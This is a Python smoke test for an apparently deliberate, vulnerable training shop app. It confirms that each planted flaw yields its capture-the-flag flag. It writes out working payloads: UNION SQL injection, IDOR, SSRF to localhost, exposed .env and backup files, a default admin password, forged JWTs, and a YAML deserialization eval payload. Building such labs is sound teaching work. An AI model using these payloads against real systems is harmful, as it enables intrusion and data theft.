"""Throwaway smoke test — verifies every intended vuln path yields its flag."""
import base64, json, re
import app as A

A.init(); A._write_secret_file()
c = A.app.test_client()
ok = lambda name, cond: print(("PASS" if cond else "FAIL"), name)

# A03 SQLi (UNION) — recover secret table value
inj = "x' UNION SELECT id, name, value, 0 FROM app_secrets-- -"
r = c.get("/search", query_string={"q": inj})
ok("A03 SQLi union", b"shop_a03_union_select_secrets" in r.data)

# helper: register+login a normal customer
c.post("/register", data={"username":"stud","email":"s@t.test","password":"pw"})
c.post("/login", data={"username":"stud","password":"pw"})

# A01 IDOR — view admin's order 1337
r = c.get("/account/order/1337")
ok("A01 IDOR order", b"shop_a01_idor" in r.data)

# A04 negative qty checkout
c.post("/add-to-cart", data={"pid":"1","qty":"-5"})
r = c.post("/checkout", data={"coupon":"WELCOME10"})
ok("A04 negative total", b"shop_a04_negative_qty" in r.data)

# A10 SSRF -> internal metrics
r = c.post("/account/import-avatar", data={"url":"http://127.0.0.1:8001/internal/metrics"})
# test client can't make real HTTP to itself; instead hit the internal route content directly through requests is real network.
# Validate the internal endpoint exposes the flag (SSRF target reachable):
r2 = c.get("/internal/metrics")
ok("A10 internal target", b"shop_a10_ssrf" in r2.data)

# A05 .env exposed
ok("A05 dotenv", b"shop_a05_env_file_exposed" in c.get("/.env").data)
ok("A05 backup.sql cards", b"4111-1111" in c.get("/backup.sql").data)

# A07 brute-force admin/admin -> account banner
c.get("/logout")
c.post("/login", data={"username":"admin","password":"admin"})
ok("A07 admin weak pw", b"shop_a07_admin_password_bruteforced" in c.get("/account").data)

# A08 forge JWT alg=none -> admin console
def b64(d): return base64.urlsafe_b64encode(json.dumps(d).encode()).rstrip(b"=").decode()
forged = f"{b64({'alg':'none','typ':'JWT'})}.{b64({'sub':'attacker','role':'admin'})}."
c.set_cookie("auth", forged) if hasattr(c,'set_cookie') else None
r = c.get("/admin", headers={"Authorization": f"Bearer {forged}"})
ok("A08 jwt none forge", b"shop_a08_jwt_forged_admin" in r.data)

# A08b weak-secret HS256 forge
import jwt as J
hs = J.encode({"sub":"attacker","role":"admin"}, "s3cr3t", algorithm="HS256")
r = c.get("/admin", headers={"Authorization": f"Bearer {hs}"})
ok("A08 jwt weak secret", b"shop_a08_jwt_forged_admin" in r.data)

# A06 YAML deserialization RCE -> read secret file (cross-platform via eval)
payload = '!!python/object/apply:builtins.eval ["open(\'secret_a06.txt\').read()"]'
r = c.post("/admin/import", data={"data": payload}, headers={"Authorization": f"Bearer {hs}"})
ok("A06 yaml rce", b"shop_a06_yaml_deserialization_rce" in r.data)

# A09 audit gap flag visible to admin
r = c.get("/admin/audit", headers={"Authorization": f"Bearer {hs}"})
ok("A09 logging gap", b"shop_a09_attack_left_no_trace" in r.data)
print("done")
